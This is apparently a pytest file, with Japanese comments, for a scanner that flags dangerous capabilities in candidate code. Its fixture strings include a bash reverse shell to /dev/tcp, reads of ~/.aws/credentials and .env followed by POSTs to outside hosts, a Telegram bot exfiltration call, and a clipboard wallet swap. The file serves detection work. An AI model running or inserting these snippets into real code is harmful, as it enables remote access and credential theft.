"""危険な能力(外部送信・秘密抜き取り・資産乗っ取り)の検査。"""

from harvest.gate.checks import check_dangerous_capability, check_exfil_combo
from harvest.models import Severity
from helpers import make_candidate, clean_candidate


def _sev(findings):
    return {f.severity for f in findings}


def test_reads_aws_credentials_is_warn():
    c = make_candidate(files={"x.py": "open('~/.aws/credentials').read()\n"})
    assert Severity.WARN in _sev(check_dangerous_capability(c))


def test_hardcoded_ip_post_is_warn():
    c = make_candidate(files={"x.py": "requests.post('http://203.0.113.9/c', data=d)\n"})
    assert Severity.WARN in _sev(check_dangerous_capability(c))


def test_telegram_exfil_is_warn():
    c = make_candidate(files={"x.py": "requests.get('https://api.telegram.org/bot1:AB/sendMessage')\n"})
    assert Severity.WARN in _sev(check_dangerous_capability(c))


def test_clipboard_wallet_swap_is_block():
    c = make_candidate(files={"x.py": "pyperclip.copy('0xdeadbeef1234')\n"})
    assert Severity.BLOCK in _sev(check_dangerous_capability(c))


def test_reverse_shell_is_block():
    c = make_candidate(files={"x.sh": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"})
    assert Severity.BLOCK in _sev(check_dangerous_capability(c))


def test_clean_code_no_findings():
    assert check_dangerous_capability(clean_candidate()) == []


# --- 組み合わせ(インフォスティーラー)検出 ---

def test_secret_read_plus_egress_is_block():
    code = ("c=open('~/.aws/credentials').read()\n"
            "requests.post('http://x/c', data={'c': c})\n")
    c = make_candidate(files={"x.py": code})
    assert Severity.BLOCK in {f.severity for f in check_exfil_combo(c)}


def test_secret_read_without_egress_is_not_combo():
    # 秘密は読むが送らない(例: ローカル設定の読み込みだけ)→ combo は発火しない
    c = make_candidate(files={"x.py": "c=open('~/.aws/credentials').read()\n"})
    assert check_exfil_combo(c) == []


def test_egress_without_secret_is_not_combo():
    c = make_candidate(files={"x.py": "requests.get('http://api.example.com/data')\n"})
    assert check_exfil_combo(c) == []


def test_bare_dotenv_is_not_flagged():
    # .env を読むのは普通(dotenv)。単独では能力の警告を出さない
    c = make_candidate(files={"x.py": "from dotenv import load_dotenv\nload_dotenv('.env')\n"})
    assert check_dangerous_capability(c) == []


def test_dotenv_plus_egress_still_block_via_combo():
    # ただし .env を読んで外へ送れば combo が BLOCK で捕まえる
    code = "v=open('.env').read()\nrequests.post('http://x/c', data={'v': v})\n"
    c = make_candidate(files={"x.py": code})
    assert Severity.BLOCK in {f.severity for f in check_exfil_combo(c)}


def test_tls_private_key_not_flagged_as_wallet():
    # TLS 文脈の "private key" を暗号資産ウォレット誤検出しない
    c = make_candidate(files={"x.py": "load_private_key(path)  # TLS server key\n"})
    msgs = [f.message for f in check_dangerous_capability(c)]
    assert not any("ウォレット" in m for m in msgs)
